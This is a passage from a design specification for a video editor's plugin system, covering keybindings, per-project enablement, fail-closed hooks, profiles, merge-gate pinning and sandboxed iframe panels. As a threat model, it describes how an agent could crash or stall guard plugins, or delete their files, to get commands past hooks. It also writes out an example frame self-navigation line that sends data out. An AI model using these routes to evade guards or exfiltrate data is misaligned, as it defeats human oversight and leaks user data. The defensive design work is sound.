| **One per slot** (a contested resource) | a key chord in a context, the active theme, the layout | **a plugin proposes, a person disposes.** A plugin's keybinding applies only where the chord is free in that context after the kernel and bundled keymaps; two plugins proposing the same chord both stay unbound and are listed as a conflict. Only a person can rebind a taken chord: by a binding of their own in the `workspace`, `user` or `local` layer, or by **selecting a keymap** (`ui.keymap`, a guarded person-layer value), whose bindings then apply because the person chose it. Reserved chords stay out of a pack keymap's reach (§5.5). Those layers and a trusted project can change the active theme or layout |

**Decision C3: installing or enabling a plugin never changes existing behaviour.** It adds named things and proposals. Changing a default, a binding, a theme or an alias takes a person: by setting a value, or by switching on a profile the plugin offers (§4.7). A pack's `suggestions` (§3.5) are listed in its install plan as **suggested defaults**; ticking one writes an ordinary `user`-layer value or alias the person can see and undo.

### 4.6 Per project: the lockfile, enablement and the project file

Three separate things, often confused:

1. **The lockfile is in the op log.** Arch §14.4's "per-project lockfile pins versions and hashes" is `Project.plugins`, written by `plugin.pin`, `plugin.unpin` and `plugin.repin` (pl §10.4). It lists only what the project's **validity or pixels** depend on: effect, transition and LUT packs, and slot schemas (§3.7). It is branch-aware, synced and replayed like any state. A missing pinned pack is `PLUGIN_MISSING` by item; nothing renders differently. No second lockfile exists.
2. **Enablement is local and is an intersection.** A plugin's contributions are offered in a project when all hold: the plugin is installed, enabled on the server and not revoked (pl §5.3); `managed` does not forbid it; the active profile's allow- or deny-list admits it (§4.7); the project file does not disable it (below); and the person has not disabled it for this project (`plugin.project.set {projectId, id, enabled}`, human-only, stored in `control.db`). Every term can only narrow what is *offered*. Disabling hides the plugin's commands, UI and content from that project (a call to one answers `PLUGIN_NOT_ENABLED_FOR_PROJECT`); it does not touch pins, so the project still validates and renders.
   - **Hooks are the exception, because removing a guard widens authority.** A plugin's hooks (a `PreCommand` or `PreMerge` handler that blocks, say) keep running for a project whatever a **project file** or a **profile** says: those two hide commands, UI and content only. Only a person's own `plugin.project.set` (or the server-wide disable, or `managed`) stops a plugin's hooks for a project; where the plugin contributes a hook on a blocking event the console says so and asks for the plugin's id typed back, and the change is audited (audit kind `plugin.project.disable {hooks: true}`; the RPC is `plugin.project.set`).
   - **A crash an agent can cause must not remove a guard.** As built, hook rows come only from enabled, active plugins (`plugins/host/hooks.ts`), so a crash loop silently dropped a plugin's hooks, and an agent can cause one: three `PLUGIN_CRASHED` job ends in ten minutes (pl §3.3, `plugins/host/crash-loop.ts`), reachable by calling the plugin's commands with arguments that crash it. The rule has three parts.
     1. **An enabled plugin that cannot run fails closed.** **As built** (commits `52989a2e` and `b33e854f`, on the integration branch at `dc79f6cb`; `hooks/plugin-closed.ts`, `plugins/host/hooks.ts`; agent §9.2 and §27.4a, pl §3.6's hooks row, which win over this paragraph). While a code plugin is **enabled** and its state is `crashLoop` or `revoked`, each of its handlers on a blocking-before event (the class `UserPrompt`, `PreCommand`, `PreMerge`, `BranchReady`, `PreRender`, `packages/contracts` `hooks.ts`; `PreRender` is inert until 6E) that would have received the event **blocks without running**: `HOOK_BLOCKED {hook: plugin:<id>/<handler>, reason: crashLoop | revoked, plugin, pluginState}`. An enabled plugin whose **manifest cannot be read** stands as `plugin:<id>/.manifest` on every blocking event its grants name (`reason: unreadable`) until it reads again. A hook job that fails `PLUGIN_CRASH_LOOP` or `PLUGIN_REVOKED` at dispatch blocks the same way. Observe-only, awaited and `PostCommand` handlers lapse. A person's disable or removal lifts them, and the owner's enable ends a crash loop. In practice "enabled and `revoked`" is a bundled plugin whose resources no longer match (pl §5.2), because a registry revocation also sets `enabled: false` (part 3). **Owner decision (2026-11-17), option (a):** while the plugin is `crashLoop` or `revoked`, a handler whose manifest says `onTimeout: allow` lapses with a notice instead of blocking, except on `PreMerge` and `PreRender`; guard handlers keep failing closed, and `unreadable` keeps blocking every handler (nothing says which is advisory). Not built yet: 7F plan Task 14.
     2. **A single failure fails closed too** (owner decision of 2026-11-15 (§14 item 16)). Before it, a timeout, one crash or a bad reply of a plugin's handler followed the event's default, which blocked for `PreMerge` only, so an agent whose crafted payload crashed, stalled or overflowed a plugin's `PreCommand` guard got that command through, any number of times (timeouts and oversized replies do not count toward a crash loop). **As built** (`f9d96ae2`, review `fd8c6da9`; `hooks/engine.ts` `failsClosed`, `hooks/plugin-closed.ts`): a plugin handler's crash, timeout, bad or oversized reply on every blocking-before event (`UserPrompt`, `PreCommand`, `BranchReady`, `PreMerge`, `PreRender`) blocks with `HOOK_BLOCKED` naming the plugin, the handler and why, with the fix; a handler that is only advisory opts out with `onTimeout: allow` in its manifest entry (host API 1.3). A plugin whose `contributes.hooks` does not decode stands as its blocking `.manifest` handler (part 1). This reverses 7F Decision 3's allow-by-default for plugin hooks; file hooks keep their own `onTimeout` (agent §9.3). A plugin handler's `onTimeout: allow` never loosens `PreMerge` or `PreRender`, as §14 item 16 specifies: they fail closed whatever it declares, and their `HOOK_BLOCKED` fix does not offer `allow` (`PLUGIN_ALWAYS_CLOSED`, `hooks/plugin-closed.ts`; coordinator decision 2026-11-17). **Deviation:** the install plan does not list each handler with its policy yet (the `blockingHooks` warning, §9, is 8J's).
     3. **Other ways a plugin stops still lift its guards.** A signed `disable` advisory's revocation sets `enabled: false` (8A), and `store-sync` disables a row whose store folder is missing (pl §5.1). Each lifts the plugin's guards as a person's disable would. An agent cannot create either where the sandbox is enforced (the registry trust and the store are server data), though its `registry.refresh` decides *when* a pending signed advisory takes effect (pl §5.3); where the sandbox is not enforced, an agent in a raw shell could delete a store folder. The target is part 1's rule for these too: a host-made disable keeps the blocking handlers failing closed until a person acknowledges it. That needs the row to record who disabled it, and is 8I's (§11). **Owner decision (2026-11-17), option (a), for the missing store folder:** a plugin with blocking hooks is never silently disabled; it stays enabled and keeps failing closed with "plugin files missing: reinstall" until it is reinstalled, disabled or removed by a person. **As built** (7F plan Task 15, #192): at start `store-sync` lists every row whose store folder is gone as `storeMissing` and logs a notice for each enabled one; an enabled code plugin whose grants name a blocking-before event in `hooks:observe` stays enabled, any other is disabled as before. While an enabled plugin's store folder is gone (at start, or deleted while the server runs: one `existsSync` a plugin at each dispatch), it stands as `plugin:<id>/.manifest` on every blocking event its grants name with `HOOK_BLOCKED {reason: storeMissing, pluginState: storeMissing}`, the message "plugin files missing: reinstall" and a fix naming `finisherd plugin install <id>@<version>`; observe-only, awaited and `PostCommand` handlers lapse. Planning the installed version again while its folder is gone plans it as an install, and the approved install keeps the row's switch. The registry revocation stays as written here.

     **What fail-closed costs.** `UserPrompt`, `PreMerge` and `PreRender` handlers see people's actions too. A crash loop an agent provokes in one project blocks, wherever the plugin receives them and until a person acts, every merge, every agent's `PreCommand`, every `UserPrompt`, the `auto` merge of every `BranchReady`, and (from 6E) every render the plugin's handlers cover; a `UserPrompt` handler that only ever added context becomes a blocker as well. On a host where the sandbox is not enforced, corrupting a plugin's manifest in the store does the same for every blocking event its grants name. That is chosen over the alternative, in which the same agent removes the guard, and the owner is asked to accept it (§14 question 15). The error and the status line name the plugin and what lifts it.
   - A person's disable also stops the plugin's warm processes for that project (they are keyed per project, pl §3.3).
3. **The project file recommends and narrows; it never installs or enables.** `finisher.customise.json`:
   ```jsonc
   {
     "plugins": { "recommend": ["@acme/looks"], "disable": ["@other/tools"] },
     "profile": "@acme/brand:client-x",
     "values":  { "defaults.captions.style": "@acme/brand:lower-third" },
     "names":   { "formatTemplate": { "delivery": "@acme/brand:client-x-9x16" } }
   }
   ```
   - `recommend` produces suggestions (the `pluginSuggestion` path of pl §5.3), never a plan, each labelled as coming from the project file.
   - **Everything in the file, `recommend` included, applies only while the project is trusted for this file:** `project_trust` gains `customiseHash`, checked separately like `rulesHash`, `hooksHash` and `promptsHash` (agent §9.4), shown in full by `finisherd project trust`. A changed file stops applying at the next read. An untrusted file applies not at all, neither its values nor its `disable`, matching the owner's rule for untrusted project rules (agent §7.2).
   - Only `projectSettable` keys and aliases are accepted (§4.3); anything else is listed as `ignored`, as untrusted prompts are.
   - **`disable` narrows what is offered; it is not a guard.** It stops applying the moment anyone edits the file, as a project's rules do (agent §7.2), so nothing should rely on a project file to keep a plugin away.
   - **A profile named by the project file is held to the same limits (it is the project speaking):** it applies **in the `project` layer**, whatever layer defines it; only its `projectSettable` values and aliases apply, its plugin list narrows as above (never hooks), and the rest is listed as `ignored`. The trust screen prints the profile expanded, and `customiseHash` covers the profile's content hash, so an update of the pack that defines it makes the file `changed` until trusted again.

### 4.7 Profiles

A **profile** is a named, switchable fragment of customisation, so that "podcast clips", "client X" and "minimal" are one switch:

```jsonc
{ "name": "client-x", "title": "msg.key",
  "values":  { "defaults.export.template": "@acme/brand:client-x-9x16", "ui.theme": "@acme/brand:dark" },
  "names":   { "captionStyle": { "default": "@acme/brand:lower-third" } },
  "plugins": { "only": ["@finisher/*", "@acme/*"] } }        // or "except": [...]
```

- **Where they come from:** the `profiles` contribution of a pack (§3.5), and so also `@local/workspace` and `@local/user`.
- **A profile applies inside the layer that defines it:** a pack's profile at the `plugin` layer (above that pack's own settings defaults), a person's own at the `user` layer. Within a layer a value set outside a profile wins over that layer's profiles, and a stronger layer always wins. So switching on a profile, a downloaded one or one's own, never overrides an explicit choice: a profile fills in what was not set.
- **Which are on:** `profiles.active`, an ordered list set by a person in the `user` or `local` layer, each entry stored with the content hash it had when switched on; a trusted project file may name one more through its `profile` key, limited as §4.6 says. Later entries win over earlier ones within a layer; the order is the person's, never install order.
- **A profile can only narrow what plugins offer** (`only` / `except`): it cannot grant, install or enable, and it never switches a hook off (§4.6, class A).
- **A profile that sets agent-facing defaults** (a default role, a role's model), or that sets any other guarded key (a default provider, §4.3) or aliases a role, prompt, skill, rubric, QA profile or provider, is agent-facing content: medium risk, never auto-updated (pl §5.3).
- **Gating content is pinned by the policy that reads it.** Some content authorises an unattended action: D14 lets an `auto` session merge into `main` only when the QA gate and the critic pass (agent §6.5), and the gate's thresholds are a QA profile, the critic's standard a rubric set. Customisation must not be a way to loosen that gate, so three rules hold for `qaProfiles` and `rubrics`, and for anything a later policy reads the same way: (1) they never auto-update (rubrics already, as agent-facing; `qaProfiles` by rule 1 below); (2) `defaults.qa.profile` and their aliases are guarded and not project-settable (§4.3); (3) **the policy pins what it gated on**: when a person enables the `auto` merge policy it records the QA profile's and the rubric set's `{id, sha256}`, and a verdict made under any other content does not satisfy it. **The critic itself is identified the same way:** by the `{id, sha256}` entries a person recorded when enabling the policy (the bundled critic unless they chose otherwise), never by a role's short name, an alias or a literal id in host code (§3.2). **When pinned gating content changes:** a bundled pack changes only with an app update, which is its approval as built (pl §5.2), so the pins of a bundled QA profile, rubric set or critic move with the app (the "installed and updated by" row of §2.3, as for bundled profiles) and the next `auto` merge's audit row names the new hashes; a registry pack's or a person's own does not move: the policy refuses with its own reason, `gateContentChanged {id}` (distinct from `unavailable`, which means the gate is not built), and merges nothing until a person confirms it again. **A critic's pin covers what its prompt depends on:** the role and the skills its prompt names, each `{id, sha256}`, so an update of a skill the critic uses also stops the policy until it is confirmed. Sub-project 10 builds the gate; rule 3 is a requirement on it, and the role-identity part is 8J's amendment to 7B (§11).
- **A switched-on profile cannot change under the person.** Content packs may update automatically when nothing widens (pl §5.3), and as built only skills, prompts, roles and rubrics are exempt as agent-facing (`ContributionKind::agent_facing`, `fin-plugin-api`). An update could therefore rewrite an active profile's defaults, its keymap or its role aliases with nobody seeing a plan. Two rules close that:
  1. **`profiles`, `ui.keymaps`, `workflows` (§3.9), `qaProfiles` and a pack's `suggestions` are behaviour-changing content**, treated as agent-facing content is: an update that adds or changes one is a widening, is never automatic, and its plan shows the diff (an amendment to 8A, §11).
  2. **Each entry of `profiles.active`, and the selected `ui.keymap`, is pinned** as `{id, sha256}`. A definition whose content no longer matches its pin stops applying and reads `changed` in `customise.get`, `server.status` and `fin status` (`PROFILE_CHANGED`) until the person switches it on again, with the difference shown. The pin is a `control.db` record; what it guards against is a legitimate update, not a local attacker (§4.2). A bundled pack's profile changes only with an app update, which is its approval as built (pl §5.2; the "installed and updated by" row of §2.3), so its pin moves with the app. A person's own `@local` profile is not pinned: editing it is the person's act. A person's approval of an update plan that showed the change re-pins the entries it showed, so nobody has to switch a profile on twice.
- **Switching is cheap and safe** by §4.1: it changes what is offered next, never what is committed.

### 4.8 The resolver and its RPCs (batch 8I)

- **One pure resolver** in `finisherd` (`customise/resolve.ts`) over the layer files, the plugin rows and the trust record, cached by the same file-metadata key as hooks and rules and by a digest of the plugin rows. With no customisation at all a lookup is a map read.
- **RPCs** (names indicative, fixed by the 8I plan):

| RPC | Scope | Answers |
|---|---|---|
| `customise.get {projectId?, keys?}` | `project.read` (server-wide: `server.read`) | each value **with its provenance** (`layer`, `profile?`, `plugin?`, `locked?`) and what it overrides. For a non-human caller the answer holds only kernel keys marked agent-visible and plugin settings with `agentVisible` (§3.12), and no provenance beyond the layer's name |
| `customise.names {projectId?, kind}` | `project.read` | every definition of that kind in reach, its qualified id, layer, and how each short name resolves (or its candidates). For a non-human caller: only kinds an agent can use in a command (caption styles, templates, presets, effects, LUTs; never roles, prompts, skills, rubrics, profiles, keymaps, themes or layouts), as qualified ids and titles, with no layer and no alias provenance |
| `customise.set {layer, projectId?, key, value}` | `settings.admin`, human-only | writes `workspace`, `user`, `local`, or the project file (which moves the project's trust to the new hash only if it was trusted with the old one, as `remember: project` does, agent §7.3) |
| `plugin.project.set`, `plugin.project.list` | `plugin.admin` (human) / `plugin.read` | per-project enablement and why a plugin is or is not offered |

- **Agents read, never write.** `fin context` may show the resolved defaults an agent needs (which template `fin render` will use). Layer files, profiles and per-project enablement are a person's.
- **Explainability is a requirement, not a nicety:** with seven layers, "why is this the default?" must be one call. Every resolved value and name carries where it came from, and the console prints it (`finisherd customise why <key> [--project]`).

---

## 5. UI extension surfaces

Pl §1.2 left "plugin browser, permission dialogs, iframe panels and declarative surfaces" to sub-project 9, which is not designed. This section is the contract between plugins and whatever client renders them. It uses only web standards, so it does not depend on the shell. **Decided (owner, 2026-11-18; Gitea #197):** the desktop shell is Electron, final (arch D10), and spike S-UI1 runs on Electron and the web client only.

### 5.1 Principles

- **U1. The server owns the contributions; clients render them.** UI contributions are manifest data, validated at install like any contribution and served by `finisherd`. A client asks what applies to a project and renders the kinds it supports. Nothing about a plugin's UI lives in a client build.
- **U2. Declarative first.** A **declarative surface** is data in a closed vocabulary, drawn by the host's own components. It gets theming, i18n, accessibility, RTL and every client for free, and runs no plugin code in any client. A **panel** is arbitrary web content in a sandboxed iframe, for what the vocabulary cannot say.
- **U3. No plugin code in the client's own context, ever.** Not in the renderer, not in a preload script, not as a component bundle. Declarative surfaces are data; panels are sandboxed documents with an opaque origin.
- **U4. No ambient authority.** A surface holds no credential, cookie, socket or storage of the app's. Everything it does is a typed message that the host checks against **the viewer's rights ∩ the plugin's grants** (pl §3.7), for the project and branch on screen.
- **U5. The user can always tell whose it is.** Every plugin surface sits inside host-drawn chrome naming the plugin. Trust dialogs (install plans, permission prompts, approval cards, sign-in, pairing, project trust) are the shell's alone, and no plugin surface can draw one, cover one or imitate its tokens (§6.2).
- **U6. Edits go through ops.** A surface changes a project only by a command of its plugin (a transaction `fin-core` validates, pl §3.8) or by the client's own ordinary ops on params and slots. No surface gets a write path of its own.

### 5.2 Kernel UI and feature UI

- **Kernel UI** (the shell): the timeline and transcript view, preview and transport, branch bar and compare, the agent conversation, review mode, libraries, settings, the plugin manager and all trust dialogs (arch §17). It is built into the client and may use anything.
- **Feature UI** is everything a feature adds around that: a rail entry and its browser, an inspector section, a side pane, an overlay, a status item, menu entries. **Bundled plugins build their feature UI from the surfaces of this section and nothing else** (Decision U-P, §14 question 6). The Generate pane, the caption-style browser, analyzer status and reframe controls are the test cases: if the vocabulary cannot express them, the vocabulary grows for everyone.
- Arch §17's left rail (Media/Libraries, Templates, Captions, Text/Lottie, Effects, Audio, Generate, Plugins) becomes: Media/Libraries and Plugins are kernel; the rest are `ui.railItems` of bundled plugins.

### 5.3 Declarative surfaces

All are content under `contributes.ui`. Strings are message keys in the plugin's catalogue (arch §17.1); icons are names from the host's set; colours are theme tokens.

| Key | What it is | Bound to |
|---|---|---|
| `ui.surfaces.statusItems` | a status-bar entry: icon, text, progress | host context, job progress, or the plugin's state document (§5.4) |
| `ui.surfaces.badges` | a mark on an item, asset, track or rail entry | an artifact's presence, a slot value, a job state |
| `ui.surfaces.toasts` | a transient notice | raised by the `ui.notify` host call from a command, job or hook |
| `ui.surfaces.panes` | a state-driven side pane: a tree of sections, rows, lists, forms, buttons, progress, thumbnails | host context and the plugin's state document |
| `ui.inspectors` | a section of the inspector for a kind of selection (an item, an effect of a qualified kind, an asset) | **ParamSpecs and slots** (§3.7); the client writes them with ordinary ops (`param.set`, `keyframe.*`, `slot.set`) as the person |
| `ui.overlays.timeline` | a lane, markers, ranges or a heat strip on the timeline | **analysis artifacts** and slot data, through a declared mapping; the client draws |
| `ui.overlays.preview` | guides, boxes and paths over the preview | artifacts (face boxes, a crop path) and params |
| `ui.railItems` | a left-rail entry that opens a pane, a panel, or a host-drawn browser of the plugin's content (styles, templates, effects, presets) | — |

- **The vocabulary is closed and small**: `section`, `row`, `text`, `list`, `field` (from the settings and argument schema subset: bool, int, number, string, enum), `button`, `progress`, `thumb` (an asset or artifact reference, never a URL or path), `empty`. A `button` runs one of the plugin's own commands with bound arguments; a `field` edits a param, a slot, one of the plugin's settings, or a pending command argument.
- **No free HTML, markdown, links or remote images.** Text is a message key with parameters, or a value explicitly typed as content, shown as plain text. A link exists only as a `button` whose URL is a **fixed string in the manifest** under one of the plugin's declared `net` origins: no part of it comes from state or context, so it cannot carry data out past the egress broker. It opens in the system browser after the host shows the address.
- **Overlays never run plugin code on the draw path.** The mapping is data (`{artifact: "scenes", marks: "boundaries", as: "marker"}`); the client queries marks for the visible window (8C's analysis reads), the server decimates (§6.4), and the frame-rate budgets of arch §17 hold whatever is installed.
- **Kernel things keep the host's names.** An inspector section may group and order kernel params, but a kernel param is shown under the host's own title, as a shell action is in a menu (§5.5); a plugin's message keys label only its own params and slots.
- **Inspectors make pack effects first-class.** A pack effect's ParamSpecs already generate controls; `ui.inspectors` only groups, orders and labels them, the same way the kernel's effects are presented.

### 5.4 State and bindings

A declarative surface reads two sources:

- **Host context**, evaluated in the client by a closed expression form (paths, comparisons, `and`/`or`/`not`; no calls, loops or arithmetic beyond comparison): selection kinds and ids, the playhead, project and branch ids, job progress by kind, artifact presence, resolved settings of the plugin, slot values. This is what `when` clauses and simple bindings use; it costs no plugin process.
  - **Decided (owner, 2026-11-19; arch D50):** the server contract gains a `ClientContext` (selection, playhead, visible range) on agent prompts. Plugin surfaces keep this host context and the bridge's `context.get` (§5.9) as designed here. Design, in the sub-project 9 plan: whether surfaces also receive `ClientContext`, whether host context and `context.get` take its shape (the visible range among it), and whether a command run from a surface carries one. (Its schema: control-plane spec §9, #319; the `UserPrompt` hook input does not carry it.)
- **The plugin's state document**, for what only the plugin can compute: a JSON value validated against the surface's declared `state` schema, at most 64 KiB, produced by
  - a **`plugin.ui` job** (`ui.render {surface, context}` → state; warm, interactive, never submittable by RPC, as every plugin kind, pl §3.4), run when the surface becomes visible or a declared dependency changes; or
  - the host call **`ui.state.set {surface, state}`** from a running command, job or hook of the same plugin.
- **State is per viewer authority.** A state document is cached under the same authority key as the process that made it (pl §3.3), so what a plugin computed for one principal is never shown to another. A `ui.state.set` from a command or hook running under an agent's authority is therefore never seen by a person, by design; what a plugin wants a person to see from there is a toast (`ui.notify`, §5.9).
- **Interaction is a command.** A button or form submits `plugin.command.run` as the viewer. There are no event handlers, callbacks or scripts in a declarative surface.
- **A write from a surface is confirmed by the host, as a panel's is** (§5.9). The button's label and bound arguments are the plugin's, and people are exempt from command rules (agent §7.2), so a `writes: true` command started from a pane, a status item or a menu entry of a plugin gets a host-drawn confirmation that names the plugin that owns the command and shows the command's own title and resolved arguments, never the button's label. One choice per plugin and project, "let this plugin's surfaces edit this project" (class A: a `control.db` record set by a human-only RPC, audited, revocable; never a layer value), lifts it for panes and panels alike. The rule is the same for every source (§2.3).

### 5.5 Command palette, context menus, keybindings

- **`ui.menus`**: `[{command | action, where: palette | context:item | context:asset | context:track | context:timeline | context:branch | toolbar:<zone>, when?, group?, order?, args?}]`. Every plugin command is in the palette by default; a menu entry adds placement. `args` bind host context to arguments by name, ids only. **A menu entry names one of the pack's own commands or a shell action, never another plugin's command**, and an entry for a shell action is shown with the host's own title and icon for that action, so a pack cannot put `delete` under the label `preview`.
- **`ui.keybindings`**: `[{chord, command | action, when?}]`, as proposals (§4.5: a plugin fills free chords only). **`ui.keymaps`**: a named, complete or partial keymap a person can select (`ui.keymap`, class V); this is how "CapCut keys" or "Premiere keys" ship as a content pack. A keymap the person selected may rebind taken chords, since selecting it was the person's act (§4.5), but never a reserved chord: only a person's own bindings can do that (below). A binding carries no label. Where a keymap names another plugin's command it is a reference by qualified id, checked at use (§3.2), and what runs is confirmed by the host under that command's own title when it writes (§5.4).
- **Reserved chords** (the shell's escape from a focused panel, the OS's own, the security-relevant ones sub-project 9 lists) can be rebound only in the `user` and `local` layers. The actions of trust dialogs (approve, allow, trust, install) are bindable by no layer. A project file binds no keys at all (§4.3).
- **Resolution is a pure function** in `@finisher/contracts` over the layers of §4.2, so the console, tests and every client agree, and its output lists conflicts instead of hiding them.
- **Before a shell exists**, `plugin.commands` (built) is already the palette's data; menus and keybindings are listed and conflict-checked, not rendered.

### 5.6 Themes

- **`ui.themes`**: `[{name, base: light | dark, tokens: {…}}]`. Tokens are a **closed table** (colour roles, typography scale, radius, density, motion), which sub-project 9 maps onto its Tailwind v4 variables. No CSS, selectors, URLs or fonts by URL; a font is a family name from a font catalog (pinned and fetched as any font).
- **Locked tokens.** The tokens that draw trust dialogs, plugin attribution chrome, destructive actions and focus rings are the shell's and cannot be themed.
- **Linted at install:** contrast of text roles against their backgrounds (WCAG AA) is a warning in the install plan; missing tokens fall back to the base theme.

### 5.7 Layouts and docking

- **`ui.layouts`**: a named arrangement of docks: which panes and panels sit in the left rail, the right column, the bottom, with sizes as fractions. The shell's dock zones are a closed set sub-project 9 defines; a layout names zones and surfaces, never coordinates.
- A pane or panel declares the zones it supports and a default; **where it actually sits is the person's** (class V, `ui.layout`), and a plugin cannot move, resize, focus or raise itself beyond asking for attention through a badge.
- A layout naming a surface whose plugin is absent skips it.

### 5.8 Sandboxed iframe panels

For what the vocabulary cannot express (a stock-footage browser, a node editor, a storyboard).

- **Contribution:** `ui.panels: [{id, title, entry: "ui/panel.html", zones, uses: [bridge methods], commands: [own command names], keepAlive?: false}]`. The files are in the package, hash-verified at install like the rest of it.
- **The frame:** `<iframe sandbox="allow-scripts allow-forms">`: no `allow-same-origin` (so the document has an opaque origin: no cookies, storage, service workers or access to the app's origin), no top navigation, popups, modals, downloads, pointer lock or fullscreen. The sandbox does **not** stop the frame navigating itself; that is closed separately (below). Permissions Policy denies every powerful feature (camera, microphone, geolocation, clipboard read, payment, USB and the rest).
- **Served by the host with headers the plugin cannot set:** a `Content-Security-Policy` of `default-src 'none'` plus script, style, image and font sources limited to the panel's own package files (`data:` and `blob:` for images), `connect-src 'none'`, `frame-src 'none'`, `form-action 'none'`, `base-uri 'none'`, no inline script and no `eval`; the CSP `sandbox` directive as well, so the document is sandboxed even if it is opened outside the frame; `frame-ancestors` limited to the app; `nosniff`; no caching across versions (the URL carries the package hash).
- **No network from a panel, which takes more than CSP.** CSP stops what the document loads and connects to; it does not stop the frame **navigating itself** (`location = "https://elsewhere/?d=…"`, a meta refresh), which would carry out anything the bridge returned, and `navigate-to` never shipped. So:
  - **Desktop shells must intercept frame navigation** and refuse every navigation of a panel frame away from its own package files, ending the panel instance (Electron's per-frame hook is `will-frame-navigate`; a client that cannot intercept is treated like the web client). **Decided (owner, 2026-11-18; Gitea #197):** S-UI1 runs on the pinned Electron and the web client only; the WebView2, WKWebView and Tauri columns are dropped (arch D10).
  - **The web client** cannot intercept a cross-origin frame's navigation. Its route is the embedding document's own CSP: a `frame-src` limited to the panel asset origin, which governs navigations of nested frames. Whether that holds for navigations the child starts itself is for spike S-UI1 to prove.
  - **Until a client has proved it confines navigation, every panel there is egress-equivalent** and loads only if the plugin's install plan carried the high-risk warning `panelEgress` and a person accepted it. There is no exemption for a panel that reads nothing through the bridge: it could still navigate itself, sending out what the person types into it, or replace itself with a remote page inside the host's chrome. With the warning accepted both remain possible there, and the plan says so in words.
  - Smaller channels (DNS prefetch, WebRTC, which `connect-src` does not cover) are sent `X-DNS-Prefetch-Control: off` and whatever policy the engine offers, measured by S-UI1 and recorded as residuals where they cannot be closed.

  A panel that needs the network asks its own backend (below), which uses brokered egress to declared origins (pl §9.3).
- **No remote code.** A panel can load only files from the installed package, so the registry's update and re-approval rules (arch §15 rule 6) cannot be sidestepped by fetching code at run time. The files are verified at install; like the rest of the store they are not re-hashed before use (pl §24.4, Decision 16), so tampering by the user's own unsandboxed processes is the same residual as for plugin executables.
- **Shell-agnostic by construction.** Sandbox attributes, CSP and `postMessage` are web standards present in Chromium and the other engines. The contract uses no Electron-only element (`<webview>`), no preload and no custom protocol semantics; a shell may add its own isolation underneath (a separate session partition, a denied permission handler) but may not weaken the above.
- **Spike S-UI1 gates panels** (§8, §13): on the pinned Electron and in the web client, verify that the frame gets its own process; how `'self'` behaves in CSP under an opaque origin; that the CSP `sandbox` directive holds on direct navigation; **that self-navigation, meta refresh, prefetch, DNS prefetch and WebRTC cannot carry data out** (by the shell's navigation hook, by the parent's `frame-src`, or not at all); that focus and the reserved chords can be taken back from a panel; and what a panel costs in memory.

### 5.9 The bridge

- **Transport:** at load the shell hands the frame one `MessagePort` (a `MessageChannel`, transferred in a single `postMessage` to that frame's window). All traffic is `{id, method, params}` and `{id, result | error}` on that port, typed by `fin-plugin-api` and generated for the panel SDK (§7.1). The shell validates every message against the schema, drops anything else, and forwards it to the server.
- **Panel instances.** Opening a panel calls `plugin.ui.open {projectId, branch, panel}` → a `panelInstance` id the **server** binds to the plugin id and version, the project and branch, the viewer's principal and a digest of the plugin's grants. Every bridge call is `plugin.ui.call {instance, method, params}` on the viewer's own connection. An instance ends on close, disconnect, plugin disable, grant change or update, and its calls then fail closed. The iframe never sees the instance id's authority: it has only the port.
- **Authorisation, per call, on the server:** the viewer's live rights ∩ the plugin's grants ∩ the panel's declared `uses`, with pl §3.6's reach checks. A method the manifest did not list in `uses` is refused though the plugin holds the permission.

| Method | Needs | Notes |
|---|---|---|
| `context.get`, `context.subscribe` | — | selection ids and kinds, playhead, project and branch ids, locale, theme tokens; ids only, never paths or names of files |
| `command.run {name, args}` | the command's own needs | **the plugin's own commands only**, listed in `commands`; the result and the commit are as for any command (pl §3.8). A `writes: true` command (and any `publish`, §3.11) needs a **host-drawn confirmation** naming the plugin and the command, unless the person chose "let this plugin's surfaces edit this project" (§5.4); writing calls are limited to 2 a second |
| `project.view`, `project.snapshot` | `project:read` | paged as for the process (pl §3.6) |
| `media.thumb {asset, at?, maxSide}` | `media:read` | image bytes for display, size-capped; never a source path or a capability URL the panel could pass on |
| `settings.get` | — | the plugin's own resolved settings; no `secretRef` values |
| `storage.get | set | remove` | `fs pluginData` | a small key-value store in the caller's `pluginData` (pl §5.1); at most 1 MiB |
| `backend.call {method, params}` | a code plugin | a `plugin.ui` job in the plugin's own process (`panel.call`); how a panel reaches the network or heavy work |
| `ui.setTitle`, `ui.setBadge`, `ui.notify`, `ui.close` | — | rate-limited (§6.4) |
| `drag.offer {kind: asset | preset | template, ref}` | — | the **host** draws the drag and performs the drop with a command; the panel never sees drop targets |

- **What a panel cannot do, by omission:** run kernel commands or raw ops, read another plugin's anything, open files, read the clipboard, navigate the app, open a window, or learn a path.
- **Agents never see panels.** A panel's content is not part of any agent's context, and a panel acts only as the person looking at it. People are exempt from command rules (agent §7.2), which is why a panel's writes are confirmed by the host instead.
- **Toasts go to people.** A `ui.notify` raised under an agent's authority (from a command an agent ran, or a hook on its event) is shown to the people watching that project, labelled with the plugin, and never enters the session.

### 5.10 Before the desktop shell exists

Everything in §5 except pixels can be built and tested on 8B (batch 8K, §8):

| Part | Without a shell |
|---|---|
| Manifest schema for `ui.*`, validation, the closed vocabulary, theme tokens, the expression form | `fin-plugin-api`, `fin-plugin validate`; generated types |
| What applies to a project | `plugin.ui.contributions {projectId}` → `{digest, …}`, filtered by enablement (§4.6) and by the surface kinds the client's handshake names |
| Declarative panes, status items, badges, toasts | the **console renders them as text**: `finisherd ui show <@id/surface> --project <p>` prints the tree with numbered actions; choosing one runs the command as the console's person, with the usual confirmation. Toasts print as console notices. This is the test vehicle pl §1.4 asks for ("every capability is driven and tested through `fin` → `finisherd`, the console") |
| State documents | the `plugin.ui` job kind and `ui.state.set`, exercised by `fin-plugin-test --profile ui` with snapshot assertions |
| Menus, palette, keybindings, keymaps | listed by `plugin.ui.contributions`; the resolver and its conflict report are a pure function with tests; `finisherd ui keys [--project]` prints the resolved keymap and conflicts |
| Themes | token validation and the contrast lint; `finisherd ui theme <id>` prints the resolved tokens |
| Inspectors, overlays | validated against ParamSpecs, slot schemas and artifact kinds; their data paths (`param.set`, `slot.set`, analysis reads) are ordinary RPCs with their own tests |
| Panels | the server half (asset serving with the headers of §5.8, panel instances, `plugin.ui.call` and its authorisation) plus a **publisher harness**, `fin-plugin dev-ui <dir>`: a local page that hosts the panel in the real sandbox and CSP against a fake bridge, in any browser. Not shipped in the app |

- **`fin` gets no UI surface.** It is agent-only (D16) and its interface stays the command registry: an agent reaches a plugin through its commands and through the artifacts and slots a surface would have shown, never through a pane's state. This also keeps plugin-authored UI text out of models (§6.3).
- **A client that lacks a surface kind skips it.** Nothing a plugin contributes may *require* a surface: a plugin whose only way to do something is a panel is unusable from the console and by agents, and `fin-plugin validate` warns when a `writes: true` capability is reachable only from a panel.

